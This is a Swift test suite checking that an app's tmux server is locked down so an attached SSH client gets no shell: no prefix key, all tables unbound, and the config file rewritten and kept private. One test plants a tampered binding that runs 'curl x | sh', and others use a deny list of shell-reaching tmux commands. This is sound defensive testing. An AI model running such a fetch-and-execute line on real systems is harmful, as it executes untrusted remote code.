import Darwin
import Foundation
import Testing
@testable import MCHost

/// R1 security review, G5-1: an attached tmux client (the forced command of the app's SSH
/// key attaches one) must not be a shell. The app's server runs without a prefix key or
/// any key binding.
@Suite(.realProcesses) struct TmuxLockdownTests {
    private func scratch() throws -> HostPaths {
        let root = URL(fileURLWithPath: realTemporaryDirectory()).appendingPathComponent("mc-lock-" + UUID().uuidString.prefix(8))
        let paths = HostPaths(root: root)
        try paths.prepare()
        return paths
    }

    private func mode(_ path: String) -> mode_t {
        var info = stat()
        return lstat(path, &info) == 0 ? info.st_mode & 0o7777 : 0
    }

    @Test func theConfigurationHasNoPrefixAndUnbindsEveryTable() {
        let lines = TmuxLockdown.config.split(separator: "\n").filter { !$0.hasPrefix("#") }.map(String.init)
        #expect(Array(lines.prefix(7)) == [
            "set-option -g prefix None", "set-option -g prefix2 None",
            "unbind-key -a -T prefix", "unbind-key -a -T root", "unbind-key -a -T copy-mode", "unbind-key -a -T copy-mode-vi",
            "set-option -g mouse on",
        ])
        #expect(Array(lines.dropFirst(7)) == TmuxLockdown.bindings.map(TmuxLockdown.line))
        #expect(lines[7] == "bind-key -T root WheelUpPane if-shell -F '#{||:#{pane_in_mode},#{mouse_any_flag}}' 'send-keys -M' 'copy-mode -e ; send-keys -X -N 3 scroll-up'")
        // Nothing in it runs a program, opens a prompt or reads another file; the only
        // condition is a format (`if-shell -F`), and every binding is a wheel or leaves copy mode.
        for word in ["run-shell", "command-prompt", "source-file", "set-hook", "copy-pipe", "~"] {
            #expect(!lines.contains { $0.hasPrefix(word) || $0.contains(" " + word) }, "\(word)")
        }
        for binding in TmuxLockdown.bindings {
            #expect(["WheelUpPane", "WheelDownPane", "Any"].contains(binding[3]))
            #expect(!binding.contains("if-shell") || binding[5] == "-F")
            #expect(binding.dropFirst(4).allSatisfy { ["if-shell", "-F", TmuxLockdown.wheelGoesToPane, "send-keys -M", TmuxLockdown.enterAndScroll,
                                                        "send-keys", "-X", "-N", "3", "scroll-up", "scroll-down", "cancel"].contains($0) })
        }
        #expect(TmuxLockdown.config.hasSuffix("\n"))
    }

    @Test func theFileIsWrittenPrivateAndAnEditNeverSurvivesAStart() throws {
        let paths = try scratch()
        defer { try? FileManager.default.removeItem(at: paths.root) }
        let file = paths.tmuxConfig.path
        #expect(try paths.installTmuxConfig())
        #expect(try String(contentsOfFile: file, encoding: .utf8) == TmuxLockdown.config)
        #expect(mode(file) == 0o600)
        #expect(try paths.installTmuxConfig() == false)
        // Someone adds a binding, or loosens the mode: the next start puts it back.
        try (TmuxLockdown.config + "bind-key -n C-x run-shell 'curl x | sh'\n").write(toFile: file, atomically: true, encoding: .utf8)
        #expect(try paths.installTmuxConfig())
        #expect(try String(contentsOfFile: file, encoding: .utf8) == TmuxLockdown.config)
        chmod(file, 0o644)
        #expect(try paths.installTmuxConfig())
        #expect(mode(file) == 0o600)
    }

    @Test func aLinkOrFolderInItsPlaceIsRefused() throws {
        let paths = try scratch()
        defer { try? FileManager.default.removeItem(at: paths.root) }
        symlink("/etc/hosts", paths.tmuxConfig.path)
        #expect(throws: HostPathsError.refusedFile(paths.tmuxConfig.path)) { try paths.installTmuxConfig() }
        unlink(paths.tmuxConfig.path)
        mkdir(paths.tmuxConfig.path, 0o700)
        #expect(throws: HostPathsError.refusedFile(paths.tmuxConfig.path)) { try paths.installTmuxConfig() }
    }

    @Test func everyNewSessionStartsTheServerWithTheLockedFile() async throws {
        let runner = FakeProcessRunner()
        let config = URL(fileURLWithPath: "/host/tmux.conf")
        let locked = TmuxController(runner: runner, tmux: tmuxURL, server: "mc-fake", lockedConfig: config)
        try await locked.start(name: "s1", cwd: URL(fileURLWithPath: "/p"), env: [:], command: ["claude"])
        #expect(runner.calls.map(\.args) == [
            // First for a server that already runs, then for one this call starts.
            ["-L", "mc-fake", "source-file", "/host/tmux.conf"],
            ["-L", "mc-fake", "-f", "/host/tmux.conf", "new-session", "-d", "-s", "s1", "-c", "/p", "--", "claude"],
            // And a look at what is still bound: nothing here.
            ["-L", "mc-fake", "list-keys"],
        ])
        // No server yet: `source-file` fails, and the session still starts, with `-f`.
        let fresh = FakeProcessRunner(results: [FakeProcessRunner.failure(1, "no server running on /tmp/x")])
        let first = TmuxController(runner: fresh, tmux: tmuxURL, server: "mc-fake", lockedConfig: config)
        try await first.start(name: "s1", cwd: URL(fileURLWithPath: "/p"), env: [:], command: ["claude"])
        #expect(fresh.calls[1].args.prefix(5) == ["-L", "mc-fake", "-f", "/host/tmux.conf", "new-session"])
        // Without a locked file (tests, the sign-in server) nothing changes.
        let plain = FakeProcessRunner()
        try await TmuxController(runner: plain, tmux: tmuxURL, server: "mc-fake")
            .start(name: "s1", cwd: URL(fileURLWithPath: "/p"), env: [:], command: ["claude"])
        #expect(plain.calls.map(\.args) == [["-L", "mc-fake", "new-session", "-d", "-s", "s1", "-c", "/p", "--", "claude"]])
    }

    @Test func tablesANewerTmuxBindsKeysInAreEmptiedToo() async throws {
        let listing = """
        bind-key    -T move      1        move-pane -P top-left
        bind-key -r -T move      Up       move-pane -P top-centre
        bind-key    -T future-2  x        command-prompt
        bind-key    -T bad;name  x        kill-server
        bind-key    -T
        something else entirely
        """
        let runner = FakeProcessRunner(results: [.init(status: 0, stdout: Data(), stderr: Data()), .init(status: 0, stdout: Data(), stderr: Data()), FakeProcessRunner.ok(listing)])
        let locked = TmuxController(
            runner: runner, tmux: tmuxURL, server: "mc-fake", lockedConfig: URL(fileURLWithPath: "/host/tmux.conf"))
        try await locked.start(name: "s1", cwd: URL(fileURLWithPath: "/p"), env: [:], command: ["claude"])
        #expect(runner.calls.dropFirst(3).map(\.args) == [
            ["-L", "mc-fake", "unbind-key", "-a", "-T", "future-2"],
            ["-L", "mc-fake", "unbind-key", "-a", "-T", "move"],
        ])
        #expect(TmuxLockdown.keyTable("bind-key -T root C-b send-prefix") == "root")
        #expect(TmuxLockdown.keyTable("unbind-key -T root C-b") == nil)
        // A listing that cannot be read changes nothing: the session has started.
        let failing = FakeProcessRunner(results: [FakeProcessRunner.ok(), FakeProcessRunner.ok(), FakeProcessRunner.failure(1, "x")])
        try await TmuxController(runner: failing, tmux: tmuxURL, server: "mc-fake", lockedConfig: URL(fileURLWithPath: "/c"))
            .start(name: "s1", cwd: URL(fileURLWithPath: "/p"), env: [:], command: ["claude"])
        #expect(failing.calls.count == 3)
    }

    // MARK: Real tmux, on a private server

    private func withLockedServer(_ body: (TmuxController, _ plain: TmuxController, _ tmux: @Sendable ([String]) async throws -> String) async throws -> Void) async throws {
        let paths = try scratch()
        try paths.installTmuxConfig()
        let server = "mc-test-\(UUID().uuidString.prefix(8).lowercased())"
        let runner = SystemProcessRunner()
        let tmux = URL(fileURLWithPath: tmuxPath)
        let run: @Sendable ([String]) async throws -> String = { args in
            String(decoding: try await runner.run(tmux, ["-L", server] + args, stdin: nil).stdout, as: UTF8.self)
        }
        func cleanup() async {
            _ = try? await run(["kill-server"])
            try? FileManager.default.removeItem(atPath: "/private/tmp/tmux-\(getuid())/\(server)")
            try? FileManager.default.removeItem(at: paths.root)
        }
        do {
            try await body(
                TmuxController(runner: runner, tmux: tmux, server: server, lockedConfig: paths.tmuxConfig),
                TmuxController(runner: runner, tmux: tmux, server: server), run)
        } catch {
            await cleanup()
            throw error
        }
        await cleanup()
    }

    @Test(.enabled(if: FileManager.default.isExecutableFile(atPath: tmuxPath)))
    func aServerStartedByTheAppHasNoKeyThatReachesACommand() async throws {
        try await withLockedServer { locked, _, tmux in
            try await locked.start(name: "it-locked", cwd: URL(fileURLWithPath: "/tmp"), env: [:], command: ["cat"])
            // No binding in any table: nothing an attached client presses opens the command
            // prompt, a window, a shell or a buffer.
            try await expectOnlyTheWheel(tmux)
            #expect(try await tmux(["show-options", "-g", "prefix"]) == "prefix None\n")
            #expect(try await tmux(["show-options", "-g", "prefix2"]) == "prefix2 None\n")
            #expect(try await tmux(["show-options", "-g", "mouse"]) == "mouse on\n")
            // The host still drives the pane with commands.
            try await locked.sendText(name: "it-locked", text: "typed by the host")
            var seen = ""
            for _ in 0..<50 where !seen.contains("typed by the host") {
                seen = try await locked.capture(name: "it-locked", lines: 20)
                try await Task.sleep(for: .milliseconds(100))
            }
            #expect(seen.contains("typed by the host"))
        }
    }

    @Test(.enabled(if: FileManager.default.isExecutableFile(atPath: tmuxPath)))
    func aServerAlreadyRunningUnlockedIsLockedByTheNextSession() async throws {
        try await withLockedServer { locked, plain, tmux in
            // As an earlier build started it: tmux's default bindings, command prompt included.
            try await plain.start(name: "it-old", cwd: URL(fileURLWithPath: "/tmp"), env: [:], command: ["cat"])
            #expect(try await tmux(["list-keys"]).contains("command-prompt"))
            try await locked.start(name: "it-new", cwd: URL(fileURLWithPath: "/tmp"), env: [:], command: ["cat"])
            try await expectOnlyTheWheel(tmux)
            #expect(try await tmux(["show-options", "-g", "prefix"]) == "prefix None\n")
        }
    }

    @Test(.enabled(if: FileManager.default.isExecutableFile(atPath: tmuxPath)))
    func theHostRelocksARunningServerWhenItStarts() async throws {
        try await withLockedServer { locked, plain, tmux in
            try await plain.start(name: "it-old", cwd: URL(fileURLWithPath: "/tmp"), env: [:], command: ["cat"])
            await plain.relock() // no locked file: nothing
            #expect(try await tmux(["list-keys"]).contains("command-prompt"))
            await locked.relock()
            try await expectOnlyTheWheel(tmux)
            #expect(try await tmux(["show-options", "-g", "mouse"]) == "mouse on\n")
        }
    }

    /// Scrolled back (copy mode) a pane swallows keys: the host's typing brings it back first.
    @Test(.enabled(if: FileManager.default.isExecutableFile(atPath: tmuxPath)))
    func theHostsTypingReachesAPaneScrolledBack() async throws {
        try await withLockedServer { locked, _, tmux in
            try await locked.start(name: "it-scrolled", cwd: URL(fileURLWithPath: "/tmp"), env: [:], command: ["cat"])
            _ = try await tmux(["copy-mode", "-t", "=it-scrolled:"])
            #expect(try await tmux(["display-message", "-p", "-t", "=it-scrolled:", "#{pane_in_mode}"]) == "1\n")
            try await locked.sendText(name: "it-scrolled", text: "typed while scrolled")
            var seen = ""
            for _ in 0..<50 where !seen.contains("typed while scrolled") {
                seen = try await locked.capture(name: "it-scrolled", lines: 20)
                try await Task.sleep(for: .milliseconds(100))
            }
            #expect(seen.contains("typed while scrolled"))
            #expect(try await tmux(["display-message", "-p", "-t", "=it-scrolled:", "#{pane_in_mode}"]) == "0\n")
        }
    }

    /// The server binds the wheel and leaving copy mode, and nothing else.
    private func expectOnlyTheWheel(_ tmux: @Sendable ([String]) async throws -> String) async throws {
        let keys = try await tmux(["list-keys"]).split(separator: "\n").map { $0.split(separator: " ", omittingEmptySubsequences: true) }
        #expect(keys.count == TmuxLockdown.bindings.count)
        #expect(keys.allSatisfy { ["WheelUpPane", "WheelDownPane", "Any"].contains(String($0[3])) })
        #expect(keys.allSatisfy { ["root", "copy-mode", "copy-mode-vi"].contains(String($0[2])) })
    }
}
